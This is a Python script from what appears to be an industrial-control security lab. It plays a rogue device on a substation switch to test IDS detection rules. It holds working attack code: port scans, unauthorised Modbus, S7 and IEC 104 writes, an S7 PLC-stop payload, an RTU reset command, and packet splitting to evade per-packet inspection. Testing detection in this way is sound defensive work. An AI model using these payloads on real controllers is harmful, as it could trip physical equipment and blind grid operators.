"""A rogue device on a station's switch, for trying the detection rules.

    python -m lab.attacker station-1
    python -m lab.attacker station-1 --pieces

It stands for a laptop that someone plugged into the station, or an RTU that was taken over: it
is inside the trust zone, so it reaches the PLCs directly, with no PEP and no login. That is
the gap docs/THREAT-BOUNDARY.md marks as a zone boundary, and it is exactly what the mirror
and Suricata are there to catch.

It speaks to the PLCs with the tablet's own code, so on the wire its writes are the same
bytes an operator's writes are. It only knows the simulated PLCs of the lab. Every step is
one JSON line with the time it began and what the PLC made of it, so ids/measure.py can tell
which alerts belong to which step, and whether the step did anything at all.

With --pieces it cuts each request in two packets. A PLC does not mind, and an IDS that looks
at one packet at a time sees nothing.
"""

import argparse
import contextlib
import json
import socket
import sys
import time
from collections.abc import Iterator
from functools import partial

from lab import tablet
from pdp import models

PORTS = (102, 502, 2404, 443, 22)
# S7 function 0x29, PLC stop: five reserved bytes, then the name of the service.
S7_STOP = b"\x29" + bytes(5) + b"\x09P_PROGRAM"
IEC104_RESET = 105


class Pieces:
    """A connection that sends each request in two packets, cut before anything that says what
    the request is."""

    CUT = 5

    def __init__(self, connection: socket.socket):
        self.connection = connection
        self.recv = connection.recv

    def sendall(self, request: bytes) -> None:
        for part in (request[: self.CUT], request[self.CUT :]):
            self.connection.sendall(part)
            time.sleep(0.02)  # or the system sends both at once


@contextlib.contextmanager
def reach(host: str, port: int, pieces: bool) -> Iterator[socket.socket | Pieces]:
    with socket.create_connection((host, port), 2) as connection:
        if pieces:
            connection.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        yield Pieces(connection) if pieces else connection


def report(attack: str, target: str, at: float, outcome: str) -> None:
    print(json.dumps({"attack": attack, "target_ip": target, "at": round(at, 3), "outcome": outcome}), flush=True)


def scan(hosts: list[str]) -> None:
    """Knock on each port of each PLC. One sweep is one step: an IDS should see it as one
    event as well, not as one per port."""
    at, found = time.time(), 0
    for host in hosts:
        for port in PORTS:
            try:
                socket.create_connection((host, port), 1).close()
                found += 1
            except OSError:
                pass
    report("scan", hosts[0], at, f"{found} open ports on {len(hosts)} PLCs")


def write(attack: str, link: type[tablet.Link], host: str, port: int, pieces: bool = False) -> None:
    """Change the first word, or throw the breaker, with nobody's leave. Then read it back."""
    at = time.time()
    try:
        with reach(host, port, pieces) as connection:
            plc = link(connection)
            before = plc.read()
            value = 1 - before if link is tablet.Iec104Link else (before + 1) % 30000
            plc.write(value)
            outcome = f"{before} -> {value}, now {plc.show()}" if plc.read() == value else "not written"
    except (OSError, tablet.Failed) as exc:
        outcome = f"failed: {exc}"
    report(attack, host, at, outcome)


def stop_s7(host: str, port: int, pieces: bool = False) -> None:
    """Ask the PLC to stop. The turbine it governs would trip; the simulated PLC refuses."""
    at = time.time()
    try:
        with reach(host, port, pieces) as connection:
            tablet.S7Link(connection).job(S7_STOP)
            outcome = "stopped"
    except (OSError, tablet.Failed) as exc:
        outcome = f"refused: {exc}"
    report("s7_stop", host, at, outcome)


def reset_rtu(host: str, port: int, pieces: bool = False) -> None:
    """Ask the RTU to restart, which blinds the control centre. The simulated RTU refuses."""
    at = time.time()
    try:
        with reach(host, port, pieces) as connection:
            tablet.Iec104Link(connection).ask(IEC104_RESET, 0, b"\x01", tablet.Iec104Link.CONFIRMED)
            outcome = "restarting"
    except (OSError, tablet.Failed) as exc:
        outcome = f"refused: {exc}"
    report("iec104_reset", host, at, outcome)


# What to do to each kind of PLC.
STEPS = {
    "iec104_rtu": (partial(write, "iec104_command", tablet.Iec104Link), reset_rtu),
    "modbus_plc": (partial(write, "modbus_write", tablet.ModbusLink),),
    "s7_plc": (partial(write, "s7_write", tablet.S7Link), stop_s7),
}


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(prog="python -m lab.attacker", description="rogue device in a station")
    parser.add_argument("station", help="which station to attack, e.g. station-1")
    parser.add_argument("--pieces", action="store_true", help="cut each request in two packets")
    args = parser.parse_args(argv)
    assets = models.load_seed(models.Asset)
    plcs = [a for a in assets if a.asset_class in models.PLC_CLASSES and a.zone == args.station]
    if not plcs:
        print(f"no PLCs in {args.station}", file=sys.stderr)
        return 2

    scan([str(plc.address) for plc in plcs])
    for asset_class, steps in STEPS.items():
        plc = next((plc for plc in plcs if plc.asset_class == asset_class), None)
        for step in steps if plc is not None else ():
            time.sleep(0.3)
            step(str(plc.address), plc.port, args.pieces)
    return 0


if __name__ == "__main__":
    sys.exit(main())
